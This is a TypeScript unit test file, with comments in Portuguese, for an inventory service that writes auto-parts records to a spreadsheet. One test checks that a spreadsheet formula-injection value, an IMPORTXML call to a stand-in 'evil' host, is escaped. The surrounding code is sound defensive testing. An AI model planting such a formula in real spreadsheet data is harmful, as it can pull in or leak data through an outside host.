import assert from 'node:assert/strict';
import { test } from 'node:test';
import { calcularProximoId } from '../server/db';
import { escaparTextoSheets, formatarDataExterna, montarLinhaPorCabecalho, normalizarGenerico } from '../server/regras';
import { META_ID_STOCK_GENERICO, ORIGEM_GENERICO } from '../server/schema';

// ─────────────────────────────────────────────── montarLinhaPorCabecalho

test('montarLinhaPorCabecalho: respeita a ORDEM do header real, não a do mapa', () => {
  const header = ['Marca', 'Descrição', 'Código'];
  const mapa = { descricao: 'Descrição', codigo: 'Código', marca: 'Marca' };
  const linha = montarLinhaPorCabecalho(header, { descricao: 'Pastilha', codigo: 'P1', marca: 'COBREQ' }, mapa);
  assert.deepEqual(linha, ['COBREQ', 'Pastilha', 'P1']);
});

test('montarLinhaPorCabecalho: coluna do header sem mapeamento fica vazia, não quebra', () => {
  const header = ['Código', 'Coluna Extra Da Planilha', 'Descrição'];
  const mapa = { descricao: 'Descrição', codigo: 'Código' };
  const linha = montarLinhaPorCabecalho(header, { descricao: 'Pastilha', codigo: 'P1' }, mapa);
  assert.deepEqual(linha, ['P1', '', 'Pastilha']);
});

test('montarLinhaPorCabecalho: nome do mapa que não existe no header lança erro com o nome', () => {
  const header = ['Código'];
  const mapa = { descricao: 'Descrição', codigo: 'Código' };
  assert.throws(
    () => montarLinhaPorCabecalho(header, { descricao: 'Pastilha', codigo: 'P1' }, mapa),
    /Descrição/,
  );
});

test('montarLinhaPorCabecalho: várias colunas faltando de uma vez listam todas na mesma mensagem', () => {
  const header = ['Código'];
  const mapa = { descricao: 'Descrição', codigo: 'Código', marca: 'Marca', cliente: 'Cliente' };
  assert.throws(
    () => montarLinhaPorCabecalho(header, {}, mapa),
    (err: any) => {
      assert.match(err.message, /Descrição/);
      assert.match(err.message, /Marca/);
      assert.match(err.message, /Cliente/);
      assert.doesNotMatch(err.message, /Código/); // essa achou, não devia estar na lista de faltantes
      return true;
    },
  );
});

test('montarLinhaPorCabecalho: valor undefined/null vira string vazia, nunca "undefined"/"null"', () => {
  const header = ['Descrição', 'Código'];
  const mapa = { descricao: 'Descrição', codigo: 'Código' };
  const linha = montarLinhaPorCabecalho(header, { descricao: 'Pastilha', codigo: undefined }, mapa);
  assert.deepEqual(linha, ['Pastilha', '']);
});

test('montarLinhaPorCabecalho: casa header/mapa mesmo com espaço sobrando de 1 dos lados (trim nos 2)', () => {
  const header = ['Descrição ', ' Código']; // espaço sobrando no header real
  const mapa = { descricao: 'Descrição', codigo: ' Código ' }; // espaço sobrando no mapa
  const linha = montarLinhaPorCabecalho(header, { descricao: 'Pastilha', codigo: 'P1' }, mapa);
  assert.deepEqual(linha, ['Pastilha', 'P1']);
});

// ─────────────────────────────────────────────── escaparTextoSheets

test('escaparTextoSheets: prefixa apóstrofo em texto não-vazio', () => {
  assert.equal(escaparTextoSheets('0123'), "'0123");
  assert.equal(escaparTextoSheets('1-2'), "'1-2");
  assert.equal(escaparTextoSheets('1E5'), "'1E5");
});

test('escaparTextoSheets: bloqueia injeção de fórmula (valor começando com "=")', () => {
  const escapado = escaparTextoSheets('=IMPORTXML("http://evil","//a")');
  assert.ok(escapado.startsWith("'"));
  assert.equal(escapado, '\'=IMPORTXML("http://evil","//a")');
});

test('escaparTextoSheets: string vazia fica vazia (não prefixa)', () => {
  assert.equal(escaparTextoSheets(''), '');
});

test('escaparTextoSheets: valor que já começa com apóstrofo não dobra o prefixo', () => {
  assert.equal(escaparTextoSheets("'já escapado"), "'já escapado");
});

// ─────────────────────────────────────────────── formatarDataExterna

test('formatarDataExterna: ISO válido vira dd/mm/aaaa', () => {
  assert.equal(formatarDataExterna('2026-09-13'), '13/09/2026');
  assert.equal(formatarDataExterna('2026-09-13T00:00:00.000Z'), '13/09/2026');
});

test('formatarDataExterna: vazio vira string vazia', () => {
  assert.equal(formatarDataExterna(''), '');
});

test('formatarDataExterna: string não-ISO/malformada vira string vazia, nunca lixo', () => {
  assert.equal(formatarDataExterna('13/09/2026'), '');
  assert.equal(formatarDataExterna('não é uma data'), '');
});

// ─────────────────────────────────────────────── normalizarGenerico

const basePecas = { descricao: 'Pastilha de freio', codigo: 'P1', marca: 'COBREQ', nova_qtd: 3, preco_unit_compra: 10.5 };

test('normalizarGenerico: origem QUARENTENA usa ctx.abertoEmCard como data_incidencia', () => {
  const r = normalizarGenerico(basePecas, {
    origem: ORIGEM_GENERICO.QUARENTENA, nomeUsuario: 'Fulano', hoje: '2026-09-20', abertoEmCard: '2026-09-01',
  });
  assert.equal(r.data_incidencia, '2026-09-01');
});

test('normalizarGenerico: origem QUARENTENA sem abertoEmCard lança erro', () => {
  assert.throws(
    () => normalizarGenerico(basePecas, { origem: ORIGEM_GENERICO.QUARENTENA, nomeUsuario: 'Fulano', hoje: '2026-09-20' }),
    /data de abertura/,
  );
});

test('normalizarGenerico: origem LOGISTICA usa ctx.hoje sempre, ignora entrada.data_incidencia', () => {
  const r = normalizarGenerico(
    { ...basePecas, data_incidencia: '2026-01-01' }, // tentativa de forçar outra data
    { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' },
  );
  assert.equal(r.data_incidencia, '2026-09-20');
});

test('normalizarGenerico: origem AVULSO exige entrada.data_incidencia e usa exatamente esse valor', () => {
  assert.throws(
    () => normalizarGenerico(basePecas, { origem: ORIGEM_GENERICO.AVULSO, nomeUsuario: 'Fulano', hoje: '2026-09-20' }),
    /data da incidência/,
  );
  const r = normalizarGenerico(
    { ...basePecas, data_incidencia: '2026-05-10' },
    { origem: ORIGEM_GENERICO.AVULSO, nomeUsuario: 'Fulano', hoje: '2026-09-20' },
  );
  assert.equal(r.data_incidencia, '2026-05-10');
});

test('normalizarGenerico: responsavel_abertura e recebedor sempre vêm de ctx.nomeUsuario, mesmo se entrada trouxer outro nome', () => {
  const r = normalizarGenerico(
    { ...basePecas, responsavel_abertura: 'Outra Pessoa', recebedor: 'Mais Outra Ainda' },
    { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano de Tal', hoje: '2026-09-20' },
  );
  assert.equal(r.responsavel_abertura, 'Fulano de Tal');
  assert.equal(r.recebedor, 'Fulano de Tal');
});

test('normalizarGenerico: data_recebimento sempre vem de ctx.hoje', () => {
  const r = normalizarGenerico(basePecas, { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' });
  assert.equal(r.data_recebimento, '2026-09-20');
});

test('normalizarGenerico: quant_estoque cai pra nova_qtd quando omitido', () => {
  const r = normalizarGenerico(basePecas, { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' });
  assert.equal(r.quant_estoque, 3);
});

test('normalizarGenerico: quant_estoque respeita valor explícito, mesmo diferente de nova_qtd', () => {
  const r = normalizarGenerico(
    { ...basePecas, quant_estoque: 1 },
    { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' },
  );
  assert.equal(r.quant_estoque, 1);
});

test('normalizarGenerico: preco_total_compra default = nova_qtd * preco_unit_compra arredondado a 2 casas', () => {
  const r = normalizarGenerico(basePecas, { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' });
  assert.equal(r.preco_total_compra, 31.5); // 3 * 10.5
});

test('normalizarGenerico: preco_total_compra respeita valor explícito', () => {
  const r = normalizarGenerico(
    { ...basePecas, preco_total_compra: 99.9 },
    { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' },
  );
  assert.equal(r.preco_total_compra, 99.9);
});

test('normalizarGenerico: embalagem/condicao_peca inválidas lançam erro claro', () => {
  assert.throws(
    () => normalizarGenerico(
      { ...basePecas, embalagem: 'Qualquer Coisa' },
      { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' },
    ),
    /Embalagem inválida/,
  );
  assert.throws(
    () => normalizarGenerico(
      { ...basePecas, condicao_peca: 'Péssima' },
      { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' },
    ),
    /Condição da peça inválida/,
  );
});

test('normalizarGenerico: embalagem/condicao_peca vazias não lançam (campo opcional)', () => {
  const r = normalizarGenerico(basePecas, { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' });
  assert.equal(r.embalagem, '');
  assert.equal(r.condicao_peca, '');
});

test('normalizarGenerico: embalagem/condicao_peca válidas passam direto', () => {
  const r = normalizarGenerico(
    { ...basePecas, embalagem: '2. Pequeno Dano', condicao_peca: '1. Ok' },
    { origem: ORIGEM_GENERICO.LOGISTICA, nomeUsuario: 'Fulano', hoje: '2026-09-20' },
  );
  assert.equal(r.embalagem, '2. Pequeno Dano');
  assert.equal(r.condicao_peca, '1. Ok');
});

// ─────────────────────────────────────────────── ID STOCK (calcularProximoId + META_ID_STOCK_GENERICO)

test('calcularProximoId + META_ID_STOCK_GENERICO: GENERICO376 -> GENERICO377', () => {
  const linhas = [{ idStock: 'GENERICO376' }];
  const [proximo] = calcularProximoId(linhas, META_ID_STOCK_GENERICO);
  assert.equal(proximo, 'GENERICO377');
});

test('calcularProximoId + META_ID_STOCK_GENERICO: GENERICO999 -> GENERICO1000 (largura cresce, não corta o número)', () => {
  const linhas = [{ idStock: 'GENERICO999' }];
  const [proximo] = calcularProximoId(linhas, META_ID_STOCK_GENERICO);
  assert.equal(proximo, 'GENERICO1000');
});

test('formatarReaisBR: vírgula decimal e 2 casas (planilha pt-BR não lê "40.51" como número)', async () => {
  const { formatarReaisBR } = await import('../server/regras');
  assert.equal(formatarReaisBR(40.51), '40,51');
  assert.equal(formatarReaisBR('40,51'), '40,51');
  assert.equal(formatarReaisBR('40.51'), '40,51');
  assert.equal(formatarReaisBR(10), '10,00');
  assert.equal(formatarReaisBR(''), '');
});
